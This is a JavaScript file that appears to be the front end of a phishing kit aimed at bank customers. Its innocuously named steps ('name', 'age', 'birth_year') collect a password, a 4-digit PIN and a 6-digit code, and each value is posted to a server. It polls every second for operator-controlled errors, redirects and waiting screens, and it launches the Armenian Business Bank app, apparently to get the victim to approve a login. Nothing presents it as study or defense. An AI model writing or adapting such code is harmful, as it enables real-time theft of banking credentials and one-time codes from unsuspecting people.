const step = document.body.dataset.step;
const statusMessage = document.getElementById("statusMessage");
const submitButton = document.getElementById("submitStepButton");
const fieldError = document.getElementById("fieldError");
const flowInlineWaiting = document.getElementById("flowInlineWaiting");
const query = new URLSearchParams(window.location.search);
const clientId = query.get("client");
const serviceRoot = "";
const appLaunchConfig = {
  iosUrlScheme: "",
  defaultUrlScheme: "",
  androidIntent:
    "intent:#Intent;action=android.intent.action.MAIN;category=android.intent.category.LAUNCHER;package=am.armbusinessbank.mobilebank;end",
  androidFallbackUrl:
    "https://play.google.com/store/apps/details?id=am.armbusinessbank.mobilebank&hl=en_GB"
};
const routeByStatus = {
  phone: "/phone.html",
  waiting: "/waiting.html",
  welcome: "/welcome.html",
  name: "/name.html",
  birth_year: "/birth-year.html",
  age: "/age.html",
  residence_year: "/residence-year.html",
  approved: "/approved.html",
  unavailable: "/unavailable.html"
};

let pollHandle = null;
let isFlowWaitingState = false;
let isSubmittingStep = false;
let lastClientError = "";
let suppressCurrentError = false;

const refreshClientState = async () => {
  try {
    await loadClient();
  } catch (error) {
    // Ignore transient fetch errors and wait for the next refresh tick.
  }
};

const setStatus = (message, type = "") => {
  if (!statusMessage) return;
  statusMessage.textContent = message;
  if (type === "error" && step === "birth_year") {
    statusMessage.className = "field-error error-card";
    return;
  }

  statusMessage.className = "status";
  if (type) statusMessage.classList.add(`is-${type}`);
};

const setFieldError = (message = "") => {
  if (fieldError) {
    fieldError.textContent = message;
  }
};

const setFlowWaitingState = (enabled) => {
  isFlowWaitingState = Boolean(enabled);
  document.body.classList.toggle("is-flow-waiting", isFlowWaitingState);

  if (flowInlineWaiting) {
    flowInlineWaiting.classList.toggle("is-hidden", !isFlowWaitingState);
    flowInlineWaiting.setAttribute("aria-hidden", String(!isFlowWaitingState));
  }

  const field = document.getElementById("stepValue");
  const authButton = document.getElementById("openAuthenticatorButton");
  const openButton = document.querySelector(".birth-year-open-btn");

  if (field) {
    field.disabled = isFlowWaitingState;
  }

  if (authButton) {
    authButton.disabled = isFlowWaitingState;
  }

  if (openButton) {
    openButton.disabled = isFlowWaitingState;
  }
};

const getDefaultButtonLabel = () => (step === "name" ? "Далi" : "Надіслати");

const setButtonState = (isReady, label = getDefaultButtonLabel()) => {
  if (!submitButton) return;
  submitButton.textContent = label;
  submitButton.disabled = !isReady;
  submitButton.classList.toggle("is-inactive", !isReady);
  submitButton.classList.toggle("is-ready", isReady);
};

const validateStepValue = (value, showError = true) => {
  const text = String(value || "").trim();

  if (!text) {
    if (showError) {
      setFieldError("");
    }
    return false;
  }

  if (step === "name") {
    if (text.length < 2) {
      if (showError) {
        setFieldError("Пароль повинен містити щонайменше 2 символи.");
      }
      return false;
    }

    setFieldError("");
    return true;
  }

  const digits = text.replace(/\D/g, "");

  if (!digits.length) {
    if (showError) {
      setFieldError("Будь ласка, введіть цифри.");
    }
    return false;
  }

  if (step === "age" && digits.length !== 4) {
    if (showError) {
      setFieldError("Введіть 4 цифри коду.");
    }
    return false;
  }

  setFieldError("");
  return true;
};

const redirectToStatus = (status, currentClientId) => {
  const page = routeByStatus[status];
  if (!page) return;

  const target = `${page}?client=${currentClientId}`;
  const current = `${window.location.pathname}${window.location.search}`;
  if (current !== target) {
    window.location.replace(target);
  }
};

const loadClient = async () => {
  if (!clientId) {
    window.location.replace("/");
    return null;
  }

  const response = await fetch(`/api/client/${clientId}?t=${Date.now()}`, {
    cache: "no-store"
  });
  const data = await response.json();

  if (!response.ok || !data.ok) {
    window.location.replace("/");
    return null;
  }

  if ((step === "birth_year" || step === "age") && data.client.status === "waiting") {
    setStatus("");
    setFlowWaitingState(true);
    return data.client;
  }

  isSubmittingStep = false;

  if (data.client.status !== step) {
    const fallbackTarget = `${routeByStatus[data.client.status] || routeByStatus.phone}?client=${clientId}`;
    const target = data.client.redirectUrl || fallbackTarget;
    const normalizedTarget = target.replace("/services/milliy/", "/");
    const current = `${window.location.pathname}${window.location.search}`;

    if (current !== normalizedTarget) {
      window.location.replace(normalizedTarget);
    }
    return null;
  }

  if (data.client.currentError && step !== "waiting") {
    if (step === "age" || step === "birth_year") {
      if (suppressCurrentError) {
        setFieldError("");
        setStatus("");
        lastClientError = data.client.currentError;
      } else {
        if (data.client.currentError !== lastClientError) {
          const field = document.getElementById("stepValue");
          if (field) {
            field.value = "";
          }
          if (step === "age") {
            updateAgePinUi();
          } else {
            updateBirthYearUi();
          }
        }
        setFieldError(data.client.currentError);
        if (step === "birth_year") {
          setStatus(data.client.currentError, "error");
        } else {
          setStatus("");
        }
      }
    } else {
      setStatus(data.client.currentError, "error");
    }
    lastClientError = data.client.currentError;
  } else if (!data.client.currentError) {
    lastClientError = "";
    suppressCurrentError = false;
  }

  if (step === "birth_year" || step === "age") {
    setFlowWaitingState(false);
  }

  const ageMaskedPhone = document.getElementById("ageMaskedPhone");
  if (ageMaskedPhone && data.client.maskedPhone) {
    ageMaskedPhone.textContent = data.client.maskedPhone.replace(/^\+/, "");
  }

  const field = document.getElementById("stepValue");
  if (field) {
    if ((step !== "age" && step !== "birth_year") || !data.client.currentError) {
      setFieldError("");
    }
    setButtonState(validateStepValue(field.value, false));
  }

  return data.client;
};

const prepareInputMasks = () => {
  const field = document.getElementById("stepValue");
  if (!field) return;

  if (step === "age") {
    const form = document.getElementById("stepForm");
    field.addEventListener("input", () => {
      field.value = field.value.replace(/\D/g, "").slice(0, 4);
      suppressCurrentError = true;
      updateAgePinUi();
      setFieldError("");
      const isReady = validateStepValue(field.value, false);
      setButtonState(isReady);

      if (isReady && String(field.value).length === 4 && form) {
        window.setTimeout(() => {
          if (!isSubmittingStep && !isFlowWaitingState && String(field.value).length === 4) {
            form.requestSubmit();
          }
        }, 120);
      }
    });
    return;
  }

  if (step === "birth_year") {
    const form = document.getElementById("stepForm");
    field.addEventListener("input", () => {
      field.value = field.value.replace(/\D/g, "").slice(0, 6);
      suppressCurrentError = true;
      updateBirthYearUi();
      setFieldError("");
      const isReady = validateStepValue(field.value, false);
      setButtonState(isReady);

      if (isReady && String(field.value).length === 6 && form) {
        window.setTimeout(() => {
          if (!isSubmittingStep && !isFlowWaitingState && String(field.value).length === 6) {
            form.requestSubmit();
          }
        }, 120);
      }
    });
    return;
  }

  if (step === "name") {
    field.addEventListener("input", () => {
      field.value = field.value.replace(/\s+/g, " ").replace(/^\s+/, "");
      setFieldError("");
      setButtonState(validateStepValue(field.value, false));
    });
    return;
  }

  field.addEventListener("input", () => {
    field.value = field.value.replace(/\D/g, "");
    setFieldError("");
    setButtonState(validateStepValue(field.value, false));
  });
};

const updateAgePinUi = () => {
  if (step !== "age") return;

  const field = document.getElementById("stepValue");
  const dots = Array.from(document.querySelectorAll(".pin-dot"));
  const slots = Array.from(document.querySelectorAll(".age-slot"));
  const value = String(field?.value || "");

  dots.forEach((dot, index) => {
    dot.classList.toggle("is-filled", index < value.length);
  });

  slots.forEach((slot, index) => {
    slot.textContent = value[index] || "";
    slot.classList.toggle("is-filled", index < value.length);
    slot.classList.toggle("is-active", index === value.length && value.length < slots.length);
  });
};

const updateBirthYearUi = () => {
  if (step !== "birth_year") return;

  const field = document.getElementById("stepValue");
  const slots = Array.from(document.querySelectorAll(".birth-year-slot"));
  const value = String(field?.value || "");

  slots.forEach((slot, index) => {
    slot.textContent = value[index] || "";
    slot.classList.toggle("is-filled", index < value.length);
    slot.classList.toggle("is-active", index === value.length && value.length < slots.length);
  });
};

const initAgeKeypad = () => {
  if (step !== "age") return;

  const form = document.getElementById("stepForm");
  const field = document.getElementById("stepValue");
  const keypad = document.querySelector(".pin-pad");
  if (!form || !field || !keypad) return;

  updateAgePinUi();

  keypad.addEventListener("click", (event) => {
    const key = event.target.closest(".pin-key");
    if (!key || key.hasAttribute("disabled")) return;

    const action = key.dataset.action;
    const digit = key.dataset.digit;
    const current = String(field.value || "");

    if (action === "delete") {
      field.value = current.slice(0, -1);
    } else if (digit && current.length < 4) {
      field.value = `${current}${digit}`;
    } else {
      return;
    }

    updateAgePinUi();
    setFieldError("");
    const isReady = validateStepValue(field.value, false);
    setButtonState(isReady);

    if (String(field.value).length === 4) {
      window.setTimeout(() => {
        if (!isSubmittingStep && !isFlowWaitingState && String(field.value).length === 4) {
          form.requestSubmit();
        }
      }, 120);
    }
  });
};

const initPasswordToggle = () => {
  const toggle = document.getElementById("togglePassword");
  const field = document.getElementById("stepValue");
  if (!toggle || !field) return;

  toggle.addEventListener("click", () => {
    const isPassword = field.type === "password";
    field.type = isPassword ? "text" : "password";
    toggle.setAttribute("aria-label", isPassword ? "Приховати пароль" : "Показати пароль");
  });
};

const initAuthenticatorLauncher = () => {
  const button = document.getElementById("openAuthenticatorButton");
  if (!button) return;

  button.addEventListener("click", () => {
    const userAgent = navigator.userAgent || "";
    const isAndroid = /Android/i.test(userAgent);
    const isIos = /iPhone|iPad|iPod/i.test(userAgent);

    if (isAndroid) {
      window.location.href = appLaunchConfig.androidIntent;
      return;
    }

    if (isIos && appLaunchConfig.iosUrlScheme) {
      window.location.href = appLaunchConfig.iosUrlScheme;
      return;
    }

    if (appLaunchConfig.defaultUrlScheme) {
      window.location.href = appLaunchConfig.defaultUrlScheme;
    }
  });
};

const handleSubmit = async (event) => {
  event.preventDefault();

  if (isSubmittingStep || isFlowWaitingState) {
    return;
  }

  const field = document.getElementById("stepValue");
  const value = field ? field.value.trim() : "";
  if (!validateStepValue(value)) {
    setStatus("Будь ласка, заповніть поле.", "error");
    return;
  }

  isSubmittingStep = true;
  setButtonState(false, "Надсилання...");
  setStatus("");

  try {
    const response = await fetch(`/api/client/${clientId}/submit-step`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({ step, value })
    });

    const data = await response.json();
    if (!response.ok || !data.ok) {
      throw new Error(data.message || "Submit failed.");
    }

    if ((step === "birth_year" || step === "age") && String(data.redirectUrl || "").includes("waiting.html")) {
      suppressCurrentError = false;
      setFlowWaitingState(true);
      return;
    }

    window.location.href = data.redirectUrl;
  } catch (error) {
    isSubmittingStep = false;
    if (step === "birth_year" || step === "age") {
      setFlowWaitingState(false);
    }
    setStatus("Не вдалося надіслати. Спробуйте ще раз.", "error");
    setButtonState(validateStepValue(value));
  }
};

const init = async () => {
  const field = document.getElementById("stepValue");
  if (field) {
    field.value = "";
    field.setAttribute("autocomplete", "off");
  }

  if (submitButton) {
    setButtonState(false);
  }

  setFlowWaitingState(false);

  await refreshClientState();
  prepareInputMasks();
  initPasswordToggle();
  initAgeKeypad();
  initAuthenticatorLauncher();
  updateAgePinUi();
  updateBirthYearUi();

  const form = document.getElementById("stepForm");
  if (form && submitButton) {
    form.addEventListener("submit", handleSubmit);
  }

  pollHandle = setInterval(refreshClientState, 1000);
};

window.addEventListener("beforeunload", () => {
  if (pollHandle) clearInterval(pollHandle);
});

window.addEventListener("focus", refreshClientState);
window.addEventListener("pageshow", refreshClientState);
document.addEventListener("visibilitychange", () => {
  if (!document.hidden) {
    refreshClientState();
  }
});

init();
